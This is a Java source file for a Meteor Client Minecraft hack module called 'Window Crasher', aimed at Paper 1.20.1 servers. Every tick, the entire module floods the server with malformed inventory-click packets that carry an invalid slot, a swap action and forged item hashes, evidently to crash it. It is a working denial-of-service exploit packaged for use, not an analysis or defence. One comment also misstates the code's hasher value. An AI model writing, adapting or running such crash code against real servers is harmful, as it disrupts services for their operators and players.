/*
 * This file is part of the Meteor Client distribution (https://github.com/MeteorDevelopment/meteor-client).
 * Copyright (c) Meteor Development.
 */

package meteordevelopment.meteorclient.systems.modules.misc;

import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.systems.modules.Categories;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.client.MinecraftClient;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.screen.sync.ComponentChangesHash;
import net.minecraft.screen.sync.ItemStackHash;

public class WindowCrash extends Module {
    private final SettingGroup sgGeneral = settings.createGroup("Crash");

    private final Setting<Integer> crashPower = sgGeneral.add(new IntSetting.Builder()
        .name("Packets per tick")
        .description("Amount of packets sent each tick")
        .defaultValue(10)
        .min(1)
        .sliderMax(20)
        .build()
    );

    private final Setting<Boolean> disableOnLeave = sgGeneral.add(new BoolSetting.Builder()
        .name("Disable on Leave")
        .description("Automatically disables when you change leave.")
        .defaultValue(true)
        .build()
    );

    public WindowCrash() {
        super(Categories.Misc, "Window Crasher", "Sends silly packets, paper 1.20.1");
    }

    @EventHandler
    private void onTick(TickEvent.Post event) {
        ScreenHandler handler = MinecraftClient.getInstance().player.currentScreenHandler;

        // 自定义 hasher（简单返回 0）
        ComponentChangesHash.ComponentHasher hasher = components -> 1;

        // 构建 modifiedStacks：槽位 0 放一个 ACACIA_BOAT 的哈希
        Int2ObjectMap<ItemStackHash> itemMap = new Int2ObjectArrayMap();
        ItemStack boatStack = new ItemStack(Items.ACACIA_BOAT, 1);
        itemMap.put(0, ItemStackHash.fromItemStack(boatStack, hasher));

        // 当前光标物品的哈希
        ItemStack cursorStack = handler.getCursorStack();
        ItemStackHash cursorHash = cursorStack.isEmpty()
            ? ItemStackHash.EMPTY
            : ItemStackHash.fromItemStack(cursorStack, hasher);

        for (int i = 0; i < crashPower.get() + 1; i++) {
            MinecraftClient.getInstance().player.networkHandler.sendPacket(
                new ClickSlotC2SPacket(
                    handler.syncId,
                    handler.getRevision(),
                    (short) 36,
                    (byte) -1,
                    SlotActionType.SWAP,
                    itemMap,
                    cursorHash
                )
            );
        }
    }

    @EventHandler
    private void onWorldChange(GameLeftEvent event) {
        if (disableOnLeave.get() && this.isActive()) {
            this.toggle();
        }
    }

}
